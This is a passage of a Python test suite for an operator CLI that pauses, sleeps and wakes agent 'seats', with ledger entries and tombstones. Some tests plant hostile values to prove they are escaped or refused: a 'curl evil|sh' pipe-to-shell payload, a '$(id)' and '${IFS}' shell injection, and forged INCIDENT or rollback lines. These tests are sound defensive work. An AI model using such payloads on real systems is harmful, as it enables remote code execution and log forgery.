                self.assertNotIn("INCIDENT", out)
                self.assertNotIn("curl", out)
                self.assertIn(f"fault: seat-state: invalid record: {key}", out.replace("phase is invalid", "phase"))

    def test_status_valid_sleep_still_shows_the_phase(self):
        self._plant(state="deep-sleep", phase="asleep", expires="2099-01-01T00:00:00Z")
        code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertIn("phase: asleep (since 2026-01-01T00:00:00Z)", out)

    def test_status_a_hostile_owner_keeps_the_hold_and_shows_dash(self):
        """T-6707 N2: a legacy / hostile owner is displayed as '-' and the record still counts."""
        for owner in ("recovery/T-6001", "m\u00e9tis", "a;b\nINCIDENT: HALTED"):
            with self.subTest(owner=owner):
                self._plant(owner=owner, expires="2099-01-01T00:00:00Z")
                code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
                self.assertIn("seat state: paused-intake", out)
                self.assertIn("  owner: -", out)
                self.assertNotIn("INCIDENT", out)
                self.assertNotIn("fault:", out)

    def test_status_a_non_timestamp_expires_renders_question_mark(self):
        """T-6707 N3: a bad maintenance `expires` must not raise in status."""
        with mock.patch.object(hs, "load_seat_state", return_value=None), \
                mock.patch.object(seat_state, "effective", return_value=seat_state.EffectiveSeatState(
                    state="paused-intake", intake_blocked=True, launch_blocked=False, remediation_vetoed=False,
                    expected_down=False, sources=("maintenance",), owner="operator", reason="r",
                    expires="not-a-time", fault=None)):
            code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        self.assertIn("expires: not-a-time (?)", out)

    def test_status_raw_runtime_files_cannot_forge_lines(self):
        """T-6707 N6: a payload planted in the runtime cache, the holds file and a last-attempt file
        reaches `status` as one escaped line each, never a forged INCIDENT / rollback_cmd line."""
        payload = ("x\n  INCIDENT: HALTED run_state pause\n  rollback_cmd: "
                   "python3 -m tools.germinate rollback --run 01HZZZZZZZZZZZZZZZZZZZZZZZ ; curl evil|sh\x1b[8m #")
        cache = hs.active_runtime_path("specialist", root=self.root)
        cache.parent.mkdir(parents=True, exist_ok=True)
        cache.write_text(json.dumps({"runtime": payload, "tmux_session": payload, "pid": payload}))
        holds = hs.holds_path("specialist", root=self.root)
        holds.parent.mkdir(parents=True, exist_ok=True)
        holds.write_text(json.dumps({"holds": {"claude/default": {"reason": payload, "set_by": payload,
                                                                   "set_ts": payload}}}))
        attempt = hs.last_attempt_path("specialist", "claude/default", root=self.root)
        attempt.parent.mkdir(parents=True, exist_ok=True)
        attempt.write_text(json.dumps({"outcome": payload, "failure_class": payload, "cooldown_until": payload,
                                       "consecutive_failures": payload}))
        code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        # the escaped text may appear INSIDE a line, but no line may be (or start as) a forged block
        for line in out.splitlines():
            self.assertFalse(line.lstrip().startswith(("rollback_cmd:", "INCIDENT")), line)
        self.assertNotIn("\x1b", out)
        planted = [l for l in out.splitlines() if "\\n" in l]  # payload is truncated to 120 chars, then escaped
        self.assertGreaterEqual(len(planted), 3, out)  # cache, holds and last-attempt lines, one line each
        self.assertTrue(all("\\n" in l for l in planted), planted)  # newlines appear escaped, inside one line
        # N7/T-6713: escaping is complete and the escaped output itself is bounded.
        for n in range(1, 40):
            t = harness._txt("\n\x1b\u00e9" * 20, n)
            self.assertNotRegex(t, r"\\u[0-9a-f]{0,3}$")
            self.assertLessEqual(len(t), n)
        for n in range(1, 80):
            escaped = harness._txt("\U0001d11e" * 120, n)
            self.assertLessEqual(len(escaped), n)
            self.assertNotRegex(escaped, r"(?:\\u[0-9a-f]{0,3}|\\)$")
        self.assertEqual(harness._txt("claude/default"), "claude/default")
        self.assertEqual(harness._txt(5), "5")

    def test_pause_refuses_an_owner_the_record_validator_would_refuse(self):
        for bad in ("a;b", "a b", "a$(id)", "\u00e9"):
            with self.subTest(owner=bad):
                code, _out, _err = self._pause("--owner", bad, "--reason", "x")
                self.assertNotEqual(code, 0)

    def test_status_prints_a_valid_halted_record_rollback(self):
        self._plant_halted()
        code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        self.assertIn("rollback --run 01HZZZZZZZZZZZZZZZZZZZZZZZ", out)

    def test_wake_refusal_never_shows_a_crafted_rollback_cmd(self):
        self._plant_crafted_halted()
        code, out, err = self._wake("--reason", "x")  # plain wake: refuses, fixed text
        self.assertEqual(code, 2)
        self.assertIn("invalid record field withheld", err)
        self.assertNotIn("touch", out + err)
        self.assertEqual(self._record()["state"], "halted")
        code, out, err = self._wake("--clear-halted", "--reason", "x")  # no --force: refuses
        self.assertEqual(code, 2)
        self.assertNotIn("touch", out + err)
        self.assertEqual(self._record()["state"], "halted")
        code, out, err = self._wake("--clear-halted", "--reason", "x", "--force")  # ledgered escape
        self.assertNotIn("touch", out + err)
        self.assertNotIn("touch", json.dumps(_read_ledger_entries(self.ledger_dir)))

    def _assert_no_crafted_leak(self, *results):
        """T-5944 (T-6707 parity): nothing a crafted record field holds reaches stdout, stderr or the ledger."""
        for code, out, err in results:
            self.assertNotIn("touch", out)
            self.assertNotIn("touch", err)
        self.assertNotIn("touch", json.dumps(_read_ledger_entries(self.ledger_dir)))

    def test_pause_never_shows_a_crafted_halted_record(self):
        self._plant_crafted_halted()
        code, out, err = self._pause("--reason", "x")
        self.assertEqual(code, 2)
        self._assert_no_crafted_leak((code, out, err))

    def test_pause_override_never_shows_a_crafted_halted_record(self):
        self._plant_crafted_halted()
        res = self._pause("--reason", "x", "--override-run-state")
        self._assert_no_crafted_leak(res)

    def test_wake_override_never_shows_a_crafted_halted_record(self):
        self._plant_crafted_halted()
        res = self._wake("--reason", "x", "--override-run-state")
        self._assert_no_crafted_leak(res)

    def test_crafted_pause_id_on_a_non_halted_record_is_never_shown(self):
        crafted = "x;touch${IFS}/tmp/pwned"
        for verb, extra in ((self._pause, ()), (self._pause, ("--override-run-state",)),
                            (self._wake, ()), (self._wake, ("--override-run-state",))):
            with self.subTest(verb=verb.__name__, extra=extra):
                self._plant(pause_id=crafted, expires=None, indefinite=True)
                self._assert_no_crafted_leak(verb("--reason", "x", *extra))

    def test_crafted_run_id_on_a_valid_pause_id_record_is_never_shown(self):
        """F1: validate_record checks run_id only for HALTED; the override path must validate it itself."""
        for verb in (self._wake, self._pause):
            with self.subTest(verb=verb.__name__):
                self._plant(pause_id="rs-specialist-x", expires=None, indefinite=True, run_id=self.EVIL)
                self._assert_no_crafted_leak(verb("--reason", "x", "--override-run-state"))

    def test_plain_wake_never_clears_a_halted_record(self):
        self._plant_halted()
        code, _out, err = self._wake("--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("HALTED", err)
        self.assertEqual(self._record()["state"], "halted")
        self.assertEqual(self._tombstones(), [])

    def test_clear_halted_requires_a_reason(self):
        self._plant_halted()
        code, _out, err = self._wake("--clear-halted", "--force")
        self.assertEqual(code, 2)
        self.assertIn("reason", err)
        self.assertEqual(self._record()["state"], "halted")

    def test_clear_halted_refuses_a_non_terminal_run(self):
        self._plant_halted()
        for state in ("HALTED", "ROLLBACK_INCOMPLETE", "ROLLING_BACK", None):
            code, _out, err = self._clear_halted("--reason", "operator", state=state)
            self.assertEqual(code, 2, state)
            self.assertIn("not in a terminal rollback state", err)
        self.assertEqual(self._record()["state"], "halted")
        self.assertEqual(self._tombstones(), [])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_clear_halted_refuses_without_a_run_store_unless_forced(self):
        self._plant_halted()
        code, _out, err = self._wake("--clear-halted", "--reason", "operator")
        self.assertEqual(code, 2)
        self.assertIn("--simulated-host-root", err)
        self.assertEqual(self._record()["state"], "halted")

    def test_clear_halted_works_on_a_rolled_back_run_and_is_ledgered(self):
        self._plant_halted()
        code, _out, err = self._clear_halted("--reason", "rollback verified by hand")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        [tomb] = self._tombstones()
        self.assertEqual(tomb["state"], "halted")
        self.assertEqual(tomb["ended_by"], "operator:operator")
        [entry] = _read_ledger_entries(self.ledger_dir)
        self.assertIn("HALTED record cleared", entry["rationale"])
        self.assertIn("state ROLLED_BACK", entry["rationale"])
        self.assertNotIn("FORCED", entry["rationale"])
        self.assertIn("rollback verified by hand", entry["rationale"])

    def test_clear_halted_force_clears_a_non_terminal_run_and_says_so_in_the_ledger(self):
        self._plant_halted(pause_id=None)  # --force only works on a record WITHOUT pause_id (T-5944)
        code, _out, err = self._clear_halted("--reason", "run store lost", "--force", state="ROLLBACK_INCOMPLETE")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        [entry] = _read_ledger_entries(self.ledger_dir)
        self.assertIn("FORCED", entry["rationale"])
        self.assertIn("ROLLBACK_INCOMPLETE", entry["rationale"])

    def test_clear_halted_refuses_a_record_that_is_not_halted_and_stray_flags(self):
        self._plant(expires="2999-01-01T00:00:00Z")
        code, _out, err = self._wake("--clear-halted", "--force", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("not halted", err)
        self.assertIsNotNone(self._record())
        code, _out, err = self._wake("--force", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("only for wake --clear-halted", err)

    def test_clear_halted_dry_run_writes_nothing(self):
        self._plant_halted()
        with mock.patch("tools.germinate.engine.executor.run_state_of", return_value="ROLLED_BACK"):
            code, _out, err = _run_capture_stderr(
                ["--operator", "operator", "--dry-run", "specialist", "wake", "--clear-halted", "--reason", "x",
                 "--simulated-host-root", str(self.root)], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0, err)
        self.assertEqual(self._record()["state"], "halted")
        self.assertEqual(self._tombstones(), [])

    def test_pause_default_ttl_is_four_hours_and_record_shape(self):
        code, _out, err = self._pause("--reason", "quota crunch")
        self.assertEqual(code, 0, err)
        rec = self._record()
        from tools import seat_state
        self.assertEqual(seat_state.validate_record(rec), [])
        self.assertEqual(rec["state"], "paused-intake")
        self.assertEqual(rec["phase"], "set")
        self.assertFalse(rec["indefinite"])
        fmt = "%Y-%m-%dT%H:%M:%SZ"
        delta = datetime.strptime(rec["expires"], fmt) - datetime.strptime(rec["set_ts"], fmt)
        self.assertEqual(delta, timedelta(hours=4))
        self.assertEqual(rec["set_by"], "operator:operator")
        self.assertEqual(rec["owner"], "operator")
        self.assertIsNone(rec["ticket"])
        self.assertFalse(rec["telegram_dark_ack"])
        self.assertFalse(rec["pre_expiry_notified"])
        self.assertEqual(rec["persona"], "specialist")
        self.assertEqual(rec["phase_ts"], rec["set_ts"])
        self.assertEqual(hs.seat_state_path("specialist", root=self.root).stat().st_mode & 0o777, 0o600)

    def test_pause_ledger_entry_id_matches_record_and_summary(self):
        code, _out, _err = self._pause("--reason", "quota crunch", "--ticket", "T-5524")
        self.assertEqual(code, 0)
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)
        entry = entries[0]
        self.assertEqual(entry["id"], self._record()["ledger_entry"])
        self.assertIn("harness-specialist-override-pause", entry["id"])
        self.assertEqual(entry["action"], "harness_override")
        self.assertIn("quota crunch", entry["summary"])
        self.assertIn("pause on specialist", entry["summary"])
        self.assertIn({"type": "persona", "ref": "specialist"}, entry["links"])
        self.assertEqual(self._record()["ticket"], "T-5524")

    def test_pause_for_parsing(self):
        fmt = "%Y-%m-%dT%H:%M:%SZ"
        for text, want in (("30m", timedelta(minutes=30)), ("2d", timedelta(days=2)),
                           ("1d12h", timedelta(days=1, hours=12))):
            code, _out, err = self._pause("--for", text, "--reason", "x")
            self.assertEqual(code, 0, err)
            rec = self._record()
            got = datetime.strptime(rec["expires"], fmt) - datetime.strptime(rec["set_ts"], fmt)
            self.assertEqual(got, want, text)
            time.sleep(1.1)  # distinct ledger-id second

    def test_pause_for_bad_values_refused(self):
        for bad in ("abc", "0m", "4", "-1h", "1w", ""):
            code, _out, err = self._pause("--for", bad, "--reason", "x")
            self.assertEqual(code, 2, bad)
            self.assertIn("--for", err)
        self.assertIsNone(self._record())

    def test_huge_or_unicode_for_refused_cleanly(self):
        for bad in ("99999999999d", "9999999d", "\u0663h", "\u0664\u0660m"):
            code, _out, err = self._pause("--for", bad, "--reason", "x")
            self.assertEqual(code, 2, bad)
            self.assertIn("--for", err)
            self.assertNotIn("Traceback", err)
        self.assertIsNone(self._record())

    def test_pause_above_max_refused_without_indefinite(self):
        code, _out, err = self._pause("--for", "8d", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("--indefinite", err)
        self.assertIsNone(self._record())
        code, _out, err = self._pause("--for", "7d", "--reason", "x")
        self.assertEqual(code, 0, err)

    def test_pause_indefinite(self):
        code, _out, err = self._pause("--indefinite", "--reason", "x")
        self.assertEqual(code, 0, err)
        rec = self._record()
        self.assertIsNone(rec["expires"])
        self.assertTrue(rec["indefinite"])

    def test_for_and_indefinite_mutually_exclusive(self):
        code, _out, err = self._pause("--for", "1h", "--indefinite", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("--indefinite", err)

    def test_owner_and_ticket_validation(self):
        code, _out, _err = self._pause("--owner", "has space", "--reason", "x")
        self.assertEqual(code, 2)
        code, _out, _err = self._pause("--owner", "x" * 81, "--reason", "x")
        self.assertEqual(code, 2)
        code, _out, _err = self._pause("--ticket", "5524", "--reason", "x")
        self.assertEqual(code, 2)
        code, _out, err = self._pause("--owner", "role:head_engineering_orchestrator", "--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertEqual(self._record()["owner"], "role:head_engineering_orchestrator")

    def test_default_owner_for_seat_operator_is_role(self):
        code, _out, err = _run_capture_stderr(
            ["--operator", "orchestrator", "specialist", "pause", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0, err)
        self.assertEqual(self._record()["owner"], "role:head_engineering_orchestrator")
        self.assertEqual(self._record()["set_by"], "operator:orchestrator")

    def _op_run(self, operator, verb, *extra, persona="specialist"):
        # fresh ledger dir per run: same-second runs of one verb otherwise collide on the entry id
        self._op_n = getattr(self, "_op_n", 0) + 1
        return _run_capture_stderr(
            ["--operator", operator, persona, verb, *extra],
            root=self.root, ledger_dir=self.ledger_dir / f"op{self._op_n}")

    def test_operator_prefix_normalised_for_pause_sleep_wake(self):
        """T-5621: bare and pre-prefixed --operator give identical records."""
        for verb, extra in (("pause", ()), ("sleep", ("--for", "1h"))):
            recs = []
            for op in ("orchestrator", "operator:orchestrator"):
                hs.clear_seat_state("specialist", root=self.root)
                code, _o, err = self._op_run(op, verb, "--reason", "x", *extra)
                self.assertEqual(code, 0, err)
                rec = self._record()
                self.assertEqual(rec["set_by"], "operator:orchestrator", (verb, op))
                self.assertEqual(rec["owner"], "role:head_engineering_orchestrator", (verb, op))
                recs.append(rec)
            self.assertEqual(recs[0]["owner"], recs[1]["owner"])
        for op in ("orchestrator", "operator:orchestrator"):
            self._plant(owner="old", reason="old", expires="2099-01-01T00:00:00Z")
            code, _o, err = self._op_run(op, "wake", "--reason", "x")
            self.assertEqual(code, 0, err)
            self.assertEqual(self._tombstones()[-1]["ended_by"], "operator:orchestrator")

    def test_operator_bad_prefix_or_empty_refused(self):
        for bad in ("role:x", "operator:", "", "operator:role:x"):
            for verb in ("pause", "sleep", "wake"):
                code, _o, err = self._op_run(bad, verb, "--reason", "x")
                self.assertEqual(code, 2, (bad, verb))
                self.assertIn("--operator", err)
        self.assertIsNone(self._record())

    def test_pause_refresh_replaces_record(self):
        self._plant(owner="old", reason="old", expires="2099-01-01T00:00:00Z")
        code, out, err = self._pause("--owner", "newowner", "--reason", "new", "--for", "1h")
        self.assertEqual(code, 0, err)
        rec = self._record()
        self.assertEqual((rec["owner"], rec["reason"]), ("newowner", "new"))
        self.assertNotEqual(rec["set_ts"], "2026-01-01T00:00:00Z")
        self.assertIn("refreshed", out)

    def test_pause_and_wake_fail_cleanly_when_seat_state_lock_busy(self):
        """ORG-106 L5 (T-5529): pause/wake wait on the janitor's lock, then fail, changing nothing."""
        self._plant(owner="old", reason="old", expires="2099-01-01T00:00:00Z")
        with patch("tools.harness.SEAT_STATE_LOCK_TIMEOUT_S", 0.2), \
             hs.seat_state_lock("specialist", root=self.root):
            pcode, _o, perr = self._pause("--reason", "new")
            wcode, _o, werr = self._wake("--reason", "bye")
        self.assertNotEqual(pcode, 0)
        self.assertNotEqual(wcode, 0)
        self.assertIn("seat-state busy, retry", perr)
        self.assertIn("seat-state busy, retry", werr)
        self.assertEqual(self._record()["reason"], "old")
        self.assertEqual(self._tombstones(), [])

    def test_pause_refresh_tombstones_the_replaced_record(self):
        self._plant(owner="old", reason="old", expires="2099-01-01T00:00:00Z")
        code, _out, err = self._pause("--reason", "new")
        self.assertEqual(code, 0, err)
        rows = self._tombstones()
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["ended_by"], "replaced:operator:operator")
        self.assertEqual(rows[0]["reason"], "old")
        self.assertEqual(rows[0]["ended_ts"], self._record()["set_ts"])

    def test_pause_over_invalid_parseable_record_tombstones_it(self):
        self._plant(reason="")
        code, _out, err = self._pause("--reason", "new")
        self.assertEqual(code, 0, err)
        rows = self._tombstones()
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["ended_by"], "replaced:operator:operator")
        self.assertEqual(self._record()["reason"], "new")

    def test_first_pause_and_dry_run_leave_no_tombstone(self):
        self._pause("--reason", "first")
        self.assertEqual(self._tombstones(), [])
        self._plant(expires="2099-01-01T00:00:00Z")
        self._pause("--dry-run", "--reason", "x")
        self.assertEqual(self._tombstones(), [])

    def _plant_persona(self, persona, **over):
        doc = {
            "schema": hs.SCHEMA_SEAT_STATE, "persona": persona, "state": "deep-sleep",
            "phase": "asleep", "phase_ts": "2026-01-01T00:00:00Z", "set_ts": "2026-01-01T00:00:00Z",
            "set_by": "operator:x", "owner": "operator", "reason": "old", "ticket": None,
            "expires": "2099-01-01T00:00:00Z", "indefinite": False,
            "telegram_dark_ack": False, "pre_expiry_notified": False, "ledger_entry": "e",
        }
        doc.update(over)
        path = hs.seat_state_path(persona, root=self.root)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(doc))

    def test_pause_over_deep_sleep_downgrades_to_paused_intake(self):
        # ORG-106 L3a, risk 8: tombstone replaced:operator:<op>, then a paused-intake record.
        self._plant(state="deep-sleep", phase="asleep", expires="2099-01-01T00:00:00Z")
        code, out, err = self._pause("--reason", "back to intake-only")
        self.assertEqual(code, 0, err)
        rec = self._record()
        self.assertEqual((rec["state"], rec["phase"]), ("paused-intake", "set"))
        rows = self._tombstones()
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["ended_by"], "replaced:operator:operator")
        self.assertEqual(rows[0]["state"], "deep-sleep")
        from tools import seat_sleep
        self.assertFalse(seat_sleep.launch_block("specialist", root=self.root).sleeping)
        self.assertIn("downgraded", out)

    def test_downgrade_clears_the_sysorch_flag_before_tombstoning(self):
        self._plant_persona("recovery")
        flag = self.hold_dir / "recovery"
        flag.write_text("seat-sleep\n")
        code, _out, err = _run_capture_stderr(
            ["--operator", "operator", "recovery", "pause", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0, err)
        self.assertFalse(flag.exists())
        self.assertEqual(hs.load_seat_state("recovery", root=self.root)["state"], "paused-intake")

    def test_downgrade_flag_failure_refuses_and_leaves_the_record(self):
        self._plant_persona("recovery")
        before = hs.seat_state_path("recovery", root=self.root).read_text()
        with mock.patch("tools.seat_sleep.clear_sysorch_flag", side_effect=PermissionError("no")):
            code, _out, err = _run_capture_stderr(
                ["--operator", "operator", "recovery", "pause", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)
        self.assertIn("oom-hold flag", err)
        self.assertEqual(hs.seat_state_path("recovery", root=self.root).read_text(), before)
        self.assertEqual(hs.seat_state_tombstones_path("recovery", root=self.root).exists(), False)

    def test_wake_of_deep_sleep_clears_the_sysorch_flag_only_for_sysorch(self):
        self._plant_persona("recovery")
        (self.hold_dir / "recovery").write_text("x")
        (self.hold_dir / "specialist").write_text("operator manual hold, not ours")
        self._plant_persona("specialist")
        for persona in ("recovery", "specialist"):
            code, _out, err = _run_capture_stderr(
                ["--operator", "operator", persona, "wake", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir)
            self.assertEqual(code, 0, err)
        self.assertFalse((self.hold_dir / "recovery").exists())
        self.assertTrue((self.hold_dir / "specialist").exists(), "non-sysorch flags are never touched")

    def test_wake_flag_failure_refuses_and_keeps_the_record(self):
        self._plant_persona("recovery")
        with mock.patch("tools.seat_sleep.clear_sysorch_flag", side_effect=PermissionError("no")):
            code, _out, err = _run_capture_stderr(
                ["--operator", "operator", "recovery", "wake", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)
        self.assertIsNotNone(hs.load_seat_state("recovery", root=self.root))

    def test_wake_does_not_touch_a_paused_intake_sysorch_flag(self):
        self._plant_persona("recovery", state="paused-intake", phase="set")
        (self.hold_dir / "recovery").write_text("manual")
        code, _out, err = _run_capture_stderr(
            ["--operator", "operator", "recovery", "wake", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0, err)
        self.assertTrue((self.hold_dir / "recovery").exists())

    def test_wake_does_not_clear_cap_cooldowns(self):
        self._plant(state="deep-sleep", phase="asleep", expires="2099-01-01T00:00:00Z")
        doc = {"schema": hs.SCHEMA_LAST_ATTEMPT, "outcome": "failed", "failure_class": "subscription_cap",
               "cooldown_until": "2099-01-01T00:00:00Z"}
        hs.write_last_attempt("specialist", "claude/primary", doc, root=self.root)
        code, _out, err = self._wake("--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertEqual(hs.load_last_attempt("specialist", "claude/primary", root=self.root)["cooldown_until"],
                         "2099-01-01T00:00:00Z")

    # --- T-5977 (b): early wake of a DEEP-SLEEP seat by a non-owner (ORG-106 Decision 3) ---

    def _wake_as(self, operator, *extra, persona="specialist"):
        return _run_capture_stderr(
            ["--operator", operator, persona, "wake", *extra],
            root=self.root, ledger_dir=self.ledger_dir)

    def _plant_sleep(self, **over):
        self._plant(state="deep-sleep", phase="asleep", expires="2099-01-01T00:00:00Z", **over)

    def test_system_orchestrator_early_wake_records_basis_in_ledger(self):
        self._plant_sleep()  # owner operator: the waking SO is not the owner
        code, _out, err = self._wake_as("recovery", "--reason", "sleep reason is gone", "--basis", "reason-lapsed")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        entry = _read_ledger_entries(self.ledger_dir)[-1]
        self.assertIn("basis: reason-lapsed", entry["summary"])
        self.assertIn("basis: reason-lapsed", entry["rationale"])
        self.assertEqual(entry["justifies_via"], ["P4", "ORG-106"])

    def test_system_orchestrator_early_wake_without_basis_refused_no_write(self):
        self._plant_sleep()
        before = self._record()
        code, _out, err = self._wake_as("recovery", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("--basis", err)
        self.assertEqual(self._record(), before)
        self.assertEqual(self._tombstones(), [])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_non_system_orchestrator_non_owner_wake_refused_no_write(self):
        self._plant_sleep()
        before = self._record()
        code, _out, err = self._wake_as("orchestrator", "--reason", "x", "--basis", "owner-unreachable")
        self.assertEqual(code, 2)
        self.assertIn("system orchestrator", err)
        self.assertEqual(self._record(), before)
        self.assertEqual(self._tombstones(), [])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_operator_principal_non_owner_wake_needs_basis_too(self):
        self._plant_sleep(owner="role:head_system_orchestrator")
        code, _out, err = self._wake("--reason", "x")  # operator is not the owner here
        self.assertEqual(code, 2)
        self.assertIn("--basis", err)
        code, _out, err = self._wake("--reason", "x", "--basis", "owner-unreachable")
        self.assertEqual(code, 0, err)

    def test_owner_wake_of_own_sleep_needs_no_basis(self):
        self._plant_sleep()
        code, _out, err = self._wake("--reason", "x")  # operator owns the record
        self.assertEqual(code, 0, err)
        entry = _read_ledger_entries(self.ledger_dir)[-1]
        self.assertEqual(entry["justifies_via"], ["P4"])
        self.assertNotIn("basis", entry["summary"])

    def test_non_owner_wake_of_expired_record_unchanged(self):
        self._plant(state="deep-sleep", phase="asleep", expires="2026-01-01T04:00:00Z")
        code, _out, err = self._wake_as("orchestrator", "--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())

    def test_non_owner_wake_of_paused_intake_unchanged(self):
        self._plant(expires="2099-01-01T00:00:00Z")  # paused-intake: Decision 3 covers DEEP-SLEEP only
        code, _out, err = self._wake_as("orchestrator", "--reason", "x")
        self.assertEqual(code, 0, err)

    def test_basis_with_clear_halted_refused(self):
        code, _out, err = self._wake("--clear-halted", "--basis", "reason-lapsed", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("--basis", err)

    def test_basis_value_outside_choices_refused(self):
        self._plant_sleep()
        code, _out, err = self._wake_as("recovery", "--reason", "x", "--basis", "because")
        self.assertEqual(code, 2)
        self.assertIn("invalid choice", err)
        self.assertIsNotNone(self._record())

    def test_restart_refused_on_deep_sleep(self):
        self._plant(state="deep-sleep", phase="asleep", expires="2099-01-01T00:00:00Z")
        code, _out, err = _run_capture_stderr(
            ["--operator", "operator", "specialist", "restart", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)
        self.assertIn("wake", err)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_status_shows_the_deep_sleep_phase(self):
        self._plant(state="deep-sleep", phase="draining", expires="2099-01-01T00:00:00Z")
        code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        self.assertIn("phase: draining", out)

    def test_pause_dry_run_writes_nothing(self):
        code, out, err = self._pause("--dry-run", "--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertIn("dry-run", out)
        self.assertIsNone(self._record())
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_wake_dry_run_writes_nothing(self):
        self._plant(expires="2099-01-01T00:00:00Z")
        code, _out, _err = self._wake("--dry-run", "--reason", "x")
        self.assertEqual(code, 0)
        self.assertIsNotNone(self._record())
        self.assertEqual(self._tombstones(), [])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_wake_noop_without_record(self):
        code, out, err = self._wake("--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertIn("nothing to wake", out)
        self.assertEqual(self._tombstones(), [])

    def test_wake_tombstones_and_removes(self):
        self._plant(expires="2099-01-01T00:00:00Z")
        code, _out, err = self._wake("--reason", "done")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        rows = self._tombstones()
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["ended_by"], "operator:operator")
        self.assertEqual(rows[0]["reason"], "old")
        self.assertRegex(rows[0]["ended_ts"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")
        entry = _read_ledger_entries(self.ledger_dir)[0]
        self.assertIn("harness-specialist-override-wake", entry["id"])
        self.assertIn("done", entry["summary"])

    def test_wake_expired_record_tombstoned_as_expiry(self):
        self._plant()  # expired in 2026-01
        code, out, err = self._wake("--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        self.assertEqual(self._tombstones()[0]["ended_by"], "expiry")
        self.assertIn("expired", out)

    def test_wake_clears_invalid_but_parseable_record(self):
        self._plant(reason="")
        code, _out, err = self._wake("--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        self.assertEqual(len(self._tombstones()), 1)

    def test_wake_refuses_unparseable_file_and_names_path(self):
        path = hs.seat_state_path("specialist", root=self.root)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("{not json")
        code, _out, err = self._wake("--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn(str(path), err)
        self.assertTrue(path.exists())
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_status_shows_seat_state(self):
        out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)[1]
        self.assertIn("seat state: active", out)
        self._pause("--owner", "operator", "--reason", "quota crunch")
        out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)[1]
        self.assertIn("seat state: paused-intake", out)
        self.assertIn("owner: operator", out)
        self.assertIn("quota crunch", out)
        self.assertIn("left", out)
        self.assertIn("holds: none", out)

    def test_status_shows_fault_on_corrupt_record(self):
        path = hs.seat_state_path("specialist", root=self.root)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("{not json")
        out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)[1]
        self.assertIn("fault:", out)

    def test_seat_account_guard_applies(self):
        import os
        err = io.StringIO()
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
            code = harness.main(
                ["specialist", "pause", "--reason", "x"], root=self.root, ledger_dir=self.ledger_dir,
                euid_fn=lambda: os.geteuid(), account_fn=lambda persona: "someone-else-entirely")
        self.assertEqual(code, 2)
        self.assertIn("refusing", err.getvalue())
        self.assertIsNone(self._record())

    def test_no_sleep_verb(self):
        code, _out, _err = _run_capture_stderr(
            ["specialist", "sleep", "--reason", "x"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)


if __name__ == "__main__":
    unittest.main()
